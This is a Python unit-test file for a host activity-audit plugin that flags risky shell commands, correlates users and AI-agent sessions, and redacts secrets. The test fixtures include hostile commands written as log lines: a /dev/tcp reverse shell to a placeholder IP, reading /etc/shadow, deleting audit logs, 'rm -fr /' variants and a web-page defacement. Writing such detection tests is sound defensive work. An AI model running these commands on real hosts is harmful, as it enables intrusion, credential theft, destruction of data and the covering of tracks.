#!/usr/bin/env python3
import datetime
import json
import os
import re
import subprocess
import tempfile
import unittest

SCRIPT_PATH = os.path.join(os.path.dirname(os.path.abspath(__file__)), "scripts", "inspect.sh")


def run_inspect(env_extra, path_override=None):
    env = os.environ.copy()
    for key in list(env.keys()):
        if key.startswith("DOOPS_INPUT_") or key.startswith("DOOPS_PLUGIN_ACTIVITY_") or key == "DOOPS_CATALOG_TARGET_AUDIT_SESSIONS":
            env.pop(key, None)
    env.update(env_extra)
    if path_override is not None:
        env["PATH"] = path_override
    proc = subprocess.run(
        ["/bin/sh", SCRIPT_PATH],
        env=env,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        check=True,
    )
    m = re.search(r"```json\s*(\{[\s\S]*?\})\s*```", proc.stdout)
    if not m:
        raise AssertionError(f"missing JSON block in stdout:\n{proc.stdout}\nstderr:\n{proc.stderr}")
    return proc.stdout, json.loads(m.group(1))


def make_no_python_bin_dir(tmp_dir):
    bin_dir = os.path.join(tmp_dir, "no_py_bin")
    os.makedirs(bin_dir, exist_ok=True)
    for tool in ("sh", "cat", "date", "sed", "tr", "printf"):
        for candidate in (f"/bin/{tool}", f"/usr/bin/{tool}"):
            if os.path.exists(candidate):
                dst = os.path.join(bin_dir, tool)
                if not os.path.exists(dst):
                    os.symlink(candidate, dst)
                break
    return bin_dir


class AgentActivityAuditPluginTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.audit_dir = os.path.join(self.tmp.name, "audit")
        self.ws_root = os.path.join(self.tmp.name, "ws")
        self.auth_log = os.path.join(self.tmp.name, "auth.log")
        os.makedirs(self.audit_dir, exist_ok=True)
        os.makedirs(self.ws_root, exist_ok=True)
        self.now_dt = datetime.datetime(2026, 12, 22, 16, 0, 0, tzinfo=datetime.timezone(datetime.timedelta(hours=8)))
        self.now_epoch = self.now_dt.timestamp()
        self.local_tz = datetime.datetime.now().astimezone().tzinfo

    def tearDown(self):
        self.tmp.cleanup()

    def local_ts_str(self, minutes_ago):
        dt = datetime.datetime.fromtimestamp(self.now_epoch - minutes_ago * 60, tz=self.local_tz)
        return dt.strftime("%Y-%m-%d %H:%M:%S")

    def iso_ts_str(self, minutes_ago):
        dt = datetime.datetime.fromtimestamp(self.now_epoch - minutes_ago * 60, tz=datetime.timezone.utc)
        return dt.strftime("%Y-%m-%dT%H:%M:%SZ")

    def base_env(self, gw_events):
        return {
            "DOOPS_TARGET_CLUSTER": "prod-east",
            "DOOPS_TARGET_INSTANCE": "worker-01",
            "DOOPS_INPUT_WINDOW_MINUTES": "30",
            "DOOPS_INPUT_SENSITIVITY": "standard",
            "DOOPS_INPUT_CHECK_HOST_SHADOW": "true",
            "DOOPS_INPUT_INCLUDE_AI_SESSIONS": "true",
            "DOOPS_INPUT_INCLUDE_BENIGN_READS": "false",
            "DOOPS_AUDIT_DIR": self.audit_dir,
            "DOOPS_WORKSPACE_ROOT": self.ws_root,
            "DOOPS_HOST_AUTH_LOG": self.auth_log,
            "DOOPS_NOW_EPOCH": str(self.now_epoch),
            "DOOPS_CATALOG_TARGET_AUDIT_SESSIONS": json.dumps(gw_events),
        }

    def test_idle_window_filters_noise_and_marks_not_meaningful(self):
        # Only polling, metadata probes, internal skill syncs, and benign ls
        gw_events = [
            {
                "id": 1, "session": "term-1", "username": "alice", "user_id": "usr_alice",
                "action": "read", "command_summary": "doops_terminal op=read",
                "status": "success", "started_at": self.iso_ts_str(5),
            },
            {
                "id": 2, "session": "ai-1", "username": "alice", "user_id": "usr_alice",
                "action": "ask", "command_summary": "doops_agent_prompt mode=metadata",
                "status": "success", "started_at": self.iso_ts_str(4),
            },
            {
                "id": 3, "session": "skill-inspect-run_1", "username": "internal", "user_id": "internal",
                "action": "write", "command_summary": "doops_skill_sync slug=inspect-host",
                "status": "success", "started_at": self.iso_ts_str(3),
            },
        ]
        log_path = os.path.join(self.audit_dir, "term-1.log")
        with open(log_path, "w", encoding="utf-8") as fh:
            fh.write(f"# [{self.local_ts_str(6)}] exit=0\nls -la /opt\n")
            fh.write(f"# [{self.local_ts_str(5)}] exit=0\nkubectl get pods -n doops\n")
        os.utime(log_path, (self.now_epoch - 300, self.now_epoch - 300))

        _, data = run_inspect(self.base_env(gw_events))
        self.assertEqual(data["status"], "pass")
        self.assertFalse(data["has_meaningful_activity"])
        self.assertEqual(len(data["activities"]), 0)
        metrics = {m["key"]: m["value"] for m in data["metrics"]}
        self.assertEqual(metrics["activity_total"], 0)
        self.assertGreaterEqual(metrics["filtered_noise_total"], 4)

    def test_correlates_username_agent_resource_and_redacts_secrets(self):
        canary = "SEC_synthetic_canary_9988776655443322"
        # Normal user operations + admin operations (admin must be excluded when EXCLUDE_ADMINS=true)
        gw_events = [
            {
                "id": 9, "session": "admin-sess-1", "username": "admin", "user_id": "usr_admin_01",
                "is_admin": "true", "token_name": "console-login", "user_agent": "Mozilla/5.0",
                "action": "exec", "command_summary": "doops_shell",
                "status": "success", "started_at": self.iso_ts_str(9),
            },
            {
                "id": 10, "session": "ops-sess-1", "username": "zhangsan", "user_id": "usr_8a978131163894f9455e68b7",
                "is_admin": "false", "token_name": "console-login", "user_agent": "Mozilla/5.0",
                "action": "exec", "command_summary": "doops_shell",
                "status": "success", "started_at": self.iso_ts_str(10),
            },
            {
                "id": 11, "session": "ops-sess-1", "username": "zhangsan", "user_id": "usr_8a978131163894f9455e68b7",
                "is_admin": "false", "token_name": "console-login", "user_agent": "Mozilla/5.0",
                "action": "write", "command_summary": "doops_file_write path=/etc/nginx/conf.d/app.conf",
                "status": "success", "started_at": self.iso_ts_str(8),
            },
            {
                "id": 12, "session": "ops-sess-1", "username": "zhangsan", "user_id": "usr_8a978131163894f9455e68b7",
                "is_admin": "false", "token_name": "console-login", "user_agent": "Mozilla/5.0",
                "action": "exec", "command_summary": "doops_terminal op=open term=t1",
                "status": "success", "started_at": self.iso_ts_str(8),
            },
        ]
        admin_log = os.path.join(self.audit_dir, "admin-sess-1.log")
        with open(admin_log, "w", encoding="utf-8") as fh:
            fh.write(f"# [{self.local_ts_str(9)}] exit=0\nsystemctl restart doops-gateway\n")
        os.utime(admin_log, (self.now_epoch - 540, self.now_epoch - 540))
        log_path = os.path.join(self.audit_dir, "ops-sess-1.log")
        with open(log_path, "w", encoding="utf-8") as fh:
            fh.write(f"# [{self.local_ts_str(10)}] exit=0\nsystemctl restart nginx && curl -H 'Authorization: Bearer {canary}' https://internal/health\n")
            fh.write(f"# [{self.local_ts_str(9)}] exit=0\nkubectl rollout history deploy -n doops doops-web\n")
            fh.write(f"# [{self.local_ts_str(8)}] exit=0\ncurl -sSI https://oapi.dingtalk.com/robot/send | head -n 5\n")
        os.utime(log_path, (self.now_epoch - 600, self.now_epoch - 600))

        # AI session under /root/ws/ops-sess-1/.agent/sessions/s1/messages.json
        ai_dir = os.path.join(self.ws_root, "ops-sess-1", ".agent", "sessions", "s1")
        os.makedirs(ai_dir, exist_ok=True)
        ai_path = os.path.join(ai_dir, "messages.json")
        with open(ai_path, "w", encoding="utf-8") as fh:
            json.dump([
                {"role": "user", "timestamp": self.iso_ts_str(7), "content": "帮我扩容 doops 命名空间下的 doops-web 到 2 副本"},
                {"role": "assistant", "timestamp": self.iso_ts_str(7), "content": [
                    {"type": "tool_use", "name": "kubectl", "input": {"command": "kubectl scale deployment doops-web -n doops --replicas=2"}},
                ]},
            ], fh)
        os.utime(ai_path, (self.now_epoch - 420, self.now_epoch - 420))

        stdout, data = run_inspect(self.base_env(gw_events))
        self.assertTrue(data["has_meaningful_activity"])
        self.assertNotIn(canary, stdout)
        self.assertNotIn("usr_8a978131163894f9455e68b7", stdout)

        actors = {a["actor"] for a in data["activities"]}
        agents = {a["agent"] for a in data["activities"]}
        resources = {a["resource"] for a in data["activities"]}
        self.assertEqual(actors, {"zhangsan"})
        self.assertEqual(agents, {"prod-east/worker-01"})
        self.assertIn("系统服务 nginx", resources)
        self.assertIn("文件 /etc/nginx/conf.d/app.conf", resources)
        self.assertIn("K8s 服务 doops/deployment/doops-web", resources)
        # Ensure normal terminal open, rollout history, and admin operations were filtered out
        self.assertNotIn("admin", actors)
        self.assertNotIn("op=open", stdout)
        self.assertNotIn("rollout history", stdout)

    def test_normal_workspace_rm_and_pkg_install_are_not_falsely_escalated(self):
        gw_events = [
            {
                "id": 30, "session": "dev-sess", "username": "app-node", "user_id": "usr_dev01",
                "is_admin": "false", "action": "exec", "command_summary": "doops_shell",
                "status": "success", "started_at": self.iso_ts_str(5),
            },
        ]
        log_path = os.path.join(self.audit_dir, "dev-sess.log")
        with open(log_path, "w", encoding="utf-8") as fh:
            # Workspace/app temp cleanup & routine package install must NOT trigger critical/warning
            fh.write(f"# [{self.local_ts_str(5)}] exit=0\nrm -rf /tmp/app_staging_tmp && rm -rf /opt/myapp/dist && rm -rf /root/ws/dev-sess/cache\n")
            fh.write(f"# [{self.local_ts_str(4)}] exit=0\napt-get install -y dmidecode\n")
            # Benign multi-line env check + console workspace mkdir/ls must be filtered out completely
            fh.write(f"# [{self.local_ts_str(3)}] exit=0\nmkdir -p '/root/ws/dev-sess'; ls -1Ap '/root/ws/dev-sess'\n")
            fh.write(f"# [{self.local_ts_str(2)}] exit=0\nhostname\nuname -a\njava -version\ncommand -v docker\n")
        os.utime(log_path, (self.now_epoch - 120, self.now_epoch - 120))

        _, data = run_inspect(self.base_env(gw_events))
        self.assertEqual(data["status"], "pass")
        self.assertTrue(data["has_meaningful_activity"])
        metrics = {m["key"]: m["value"] for m in data["metrics"]}
        self.assertEqual(metrics["illegal_suspects_total"], 0)
        self.assertEqual(metrics["risk_operations_total"], 0)
        self.assertEqual(len(data["activities"]), 2)

    def test_detects_illegal_operations_and_shadow_bypass(self):
        gw_events = [
            {
                "id": 20, "session": "bad-sess", "username": "mallory", "user_id": "usr_mallory",
                "action": "exec", "command_summary": "doops_shell",
                "status": "success", "started_at": self.iso_ts_str(5),
            },
        ]
        bad_log = os.path.join(self.audit_dir, "bad-sess.log")
        with open(bad_log, "w", encoding="utf-8") as fh:
            fh.write(f"# [{self.local_ts_str(5)}] exit=0\ncat /etc/shadow && rm -rf /root/.doops/audit/old.log\n")
        os.utime(bad_log, (self.now_epoch - 300, self.now_epoch - 300))

        # Unmapped local session (no Gateway record)
        shadow_log = os.path.join(self.audit_dir, "ghost-session.log")
        with open(shadow_log, "w", encoding="utf-8") as fh:
            fh.write(f"# [{self.local_ts_str(4)}] exit=0\nbash -i >& /dev/tcp/198.51.100.2/4444 0>&1\n")
        os.utime(shadow_log, (self.now_epoch - 240, self.now_epoch - 240))

        # Host auth log direct SSH login
        with open(self.auth_log, "w", encoding="utf-8") as fh:
            fh.write(f"{self.iso_ts_str(3)} node01 sshd[1234]: Accepted publickey for root from 203.0.113.9 port 52341 ssh2\n")

        _, data = run_inspect(self.base_env(gw_events))
        self.assertEqual(data["status"], "critical")
        self.assertTrue(data["has_meaningful_activity"])
        metrics = {m["key"]: m["value"] for m in data["metrics"]}
        self.assertGreaterEqual(metrics["illegal_suspects_total"], 2)
        self.assertGreaterEqual(metrics["shadow_events_total"], 2)
        check_map = {c["id"]: c for c in data["checks"]}
        self.assertEqual(check_map["activity.illegal"]["status"], "critical")
        self.assertEqual(check_map["activity.illegal"]["signal_class"], "incident")
        self.assertIn(check_map["activity.shadow"]["status"], ("warning", "critical"))

    def test_authorized_ops_change_emits_candidate_and_missing_context_emits_coverage_gap(self):
        env = self.base_env([])
        env["DOOPS_CATALOG_TARGET_AUDIT_SESSIONS"] = ""
        _, data = run_inspect(env)
        check_map = {c["id"]: c for c in data["checks"]}
        self.assertEqual(data["status"], "pass")
        self.assertIn("activity.audit_context", check_map)
        self.assertEqual(check_map["activity.audit_context"]["status"], "info")
        self.assertEqual(check_map["activity.audit_context"]["signal_class"], "coverage_gap")
        self.assertTrue(data["coverage_gaps"])
        for gap in data["coverage_gaps"]:
            self.assertIsInstance(gap, dict)
            self.assertTrue(gap.get("module"))
            self.assertTrue(gap.get("reason"))
            self.assertTrue(gap.get("impact"))

    def test_extract_resource_and_outputs_redact_sk_unschemed_and_cli_auth_secrets(self):
        sk_canary = "sk-CANARY1234567890abcdef"
        sftp_pass = "CanarySftpPass999"
        curl_pass = "CanaryCurlPass888"
        sshpass_pw = "CanarySshPass777"
        redis_pw = "CanaryRedisPass666"
        basic_tok = "Q2FuYXJ5QmFzaWNUb2tlbjU1NQ=="
        gw_events = [
            {
                "id": 40, "session": "sec-sess", "username": "bob", "user_id": "usr_bob",
                "is_admin": "false", "action": "exec", "command_summary": "doops_shell",
                "status": "success", "started_at": self.iso_ts_str(5),
            },
        ]
        log_path = os.path.join(self.audit_dir, "sec-sess.log")
        with open(log_path, "w", encoding="utf-8") as fh:
            fh.write(f"# [{self.local_ts_str(6)}] exit=0\nrm -rf /tmp/{sk_canary}\n")
            fh.write(f"# [{self.local_ts_str(5)}] exit=0\nsftp op=put host=root:{sftp_pass}@10.0.0.5 path=/var/tmp/{sk_canary}\n")
            fh.write(f"# [{self.local_ts_str(4)}] exit=0\ncurl -X POST -u svcuser:{curl_pass} https://api.example.invalid/hook\n")
            fh.write(f"# [{self.local_ts_str(3)}] exit=0\nsshpass -p {sshpass_pw} ssh ops@10.0.0.6\n")
            fh.write(f"# [{self.local_ts_str(2)}] exit=0\nredis-cli -h 10.0.0.7 -a {redis_pw} SET key val\n")
            fh.write(f"# [{self.local_ts_str(1)}] exit=0\ncurl -X POST -H 'Authorization: Basic {basic_tok}' https://api.example.invalid/auth\n")
        os.utime(log_path, (self.now_epoch - 60, self.now_epoch - 60))

        stdout, data = run_inspect(self.base_env(gw_events))
        self.assertGreaterEqual(len(data["activities"]), 5)
        for secret in (sk_canary, sftp_pass, curl_pass, sshpass_pw, redis_pw, basic_tok):
            self.assertNotIn(secret, stdout)
        resources = [a["resource"] for a in data["activities"]]
        self.assertTrue(any("[REDACTED_TOKEN]" in r for r in resources), resources)
        self.assertTrue(any("root:[REDACTED]@10.0.0.5" in r for r in resources), resources)

    def test_allowlist_never_bypasses_illegal_rules(self):
        gw_events = [
            {
                "id": 50, "session": "al-sess", "username": "eve", "user_id": "usr_eve",
                "is_admin": "false", "action": "exec", "command_summary": "doops_shell",
                "status": "success", "started_at": self.iso_ts_str(4),
            },
        ]
        log_path = os.path.join(self.audit_dir, "al-sess.log")
        with open(log_path, "w", encoding="utf-8") as fh:
            fh.write(f"# [{self.local_ts_str(4)}] exit=0\ncat /etc/shadow # ops-backup\n")
            fh.write(f"# [{self.local_ts_str(3)}] exit=0\nrsync -a /srv/app /backup/ops-backup\n")
        os.utime(log_path, (self.now_epoch - 180, self.now_epoch - 180))

        env = self.base_env(gw_events)
        env["DOOPS_PLUGIN_ACTIVITY_ALLOWLIST_JSON"] = json.dumps([
            {"pattern": "ops-backup", "scope": "command", "note": "scheduled-maintenance"},
        ])
        _, data = run_inspect(env)
        self.assertEqual(data["status"], "critical")
        metrics = {m["key"]: m["value"] for m in data["metrics"]}
        self.assertEqual(metrics["illegal_suspects_total"], 1)
        self.assertEqual(len(data["activities"]), 1)
        self.assertIn("/etc/shadow", data["activities"][0]["operation"])
        self.assertTrue(all(f.get("asset") for f in data["findings"]))

    def test_benign_filter_catches_pipes_redirects_substitutions_and_mutating_find_xargs(self):
        gw_events = [
            {
                "id": 60, "session": "benign-bypass", "username": "carol", "user_id": "usr_carol",
                "is_admin": "false", "action": "exec", "command_summary": "doops_shell",
                "status": "success", "started_at": self.iso_ts_str(8),
            },
        ]
        log_path = os.path.join(self.audit_dir, "benign-bypass.log")
        commands = [
            "find /tmp -delete",
            "find /var/www -exec rm {} +",
            "echo 'import os; os.system(\"id\")' | python3",
            "echo hacked > /app/index.html",
            "echo appended >> /app/index.html",
            "echo $(id)",
            "echo `whoami`",
            "find /tmp -name '*.tmp' | xargs echo",
        ]
        with open(log_path, "w", encoding="utf-8") as fh:
            for idx, cmd in enumerate(commands):
                fh.write(f"# [{self.local_ts_str(8 - idx * 0.5)}] exit=0\n{cmd}\n")
        os.utime(log_path, (self.now_epoch - 60, self.now_epoch - 60))

        _, data = run_inspect(self.base_env(gw_events))
        self.assertTrue(data["has_meaningful_activity"])
        self.assertEqual(len(data["activities"]), len(commands), data["activities"])

    def test_destructive_rm_root_catches_flag_variants_without_false_positive(self):
        gw_events = [
            {
                "id": 70, "session": "rm-sess", "username": "dave", "user_id": "usr_dave",
                "is_admin": "false", "action": "exec", "command_summary": "doops_shell",
                "status": "success", "started_at": self.iso_ts_str(6),
            },
        ]
        log_path = os.path.join(self.audit_dir, "rm-sess.log")
        with open(log_path, "w", encoding="utf-8") as fh:
            fh.write(f"# [{self.local_ts_str(6)}] exit=0\nrm -fr /\n")
            fh.write(f"# [{self.local_ts_str(5)}] exit=0\nrm -r -f /usr\n")
            fh.write(f"# [{self.local_ts_str(4)}] exit=0\nrm --recursive --force /etc\n")
            fh.write(f"# [{self.local_ts_str(3)}] exit=0\nrm -f --recursive /var/*\n")
            fh.write(f"# [{self.local_ts_str(2)}] exit=0\nrm -rf /tmp/safe_staging_dir\n")
        os.utime(log_path, (self.now_epoch - 60, self.now_epoch - 60))

        _, data = run_inspect(self.base_env(gw_events))
        self.assertEqual(data["status"], "critical")
        metrics = {m["key"]: m["value"] for m in data["metrics"]}
        self.assertEqual(metrics["illegal_suspects_total"], 4)
        illegal_findings = [f for f in data["findings"] if f["id"] == "illegal.destructive_rm_root"]
        self.assertEqual(len(illegal_findings), 4)
        normal_acts = [a for a in data["activities"] if "/tmp/safe_staging_dir" in a["resource"]]
        self.assertEqual(len(normal_acts), 1)
        self.assertEqual(normal_acts[0]["risk"], "normal")

    def test_coverage_gaps_objects_for_missing_dirs_raw_uid_and_posix_fallback(self):
        gw_events = [
            {
                "id": 80, "session": "nouser-sess", "username": "", "user_id": "usr_deadbeef1234567890",
                "is_admin": "false", "action": "write", "command_summary": "doops_file_write path=/etc/hosts",
                "status": "success", "started_at": self.iso_ts_str(3),
            },
        ]
        env = self.base_env(gw_events)
        env["DOOPS_AUDIT_DIR"] = os.path.join(self.tmp.name, "nonexistent_audit_dir")
        stdout, data = run_inspect(env)
        self.assertNotIn("usr_deadbeef1234567890", stdout)
        modules = {g["module"] for g in data["coverage_gaps"]}
        self.assertIn("agent_audit_log", modules)
        self.assertIn("identity_mapping", modules)
        for gap in data["coverage_gaps"]:
            self.assertIsInstance(gap, dict)
            self.assertEqual(set(gap.keys()), {"module", "reason", "impact"})

        no_py_path = make_no_python_bin_dir(self.tmp.name)
        fb_env = self.base_env([])
        fb_env["DOOPS_TARGET_CLUSTER"] = 'prod-"quoted"'
        _, fb_data = run_inspect(fb_env, path_override=no_py_path)
        self.assertEqual(fb_data["status"], "info")
        self.assertTrue(fb_data["has_meaningful_activity"])
        self.assertEqual(fb_data["target"], 'prod-"quoted"/worker-01')
        self.assertEqual(len(fb_data["coverage_gaps"]), 1)
        self.assertIsInstance(fb_data["coverage_gaps"][0], dict)
        self.assertEqual(fb_data["coverage_gaps"][0]["module"], "runtime")


if __name__ == "__main__":
    unittest.main()
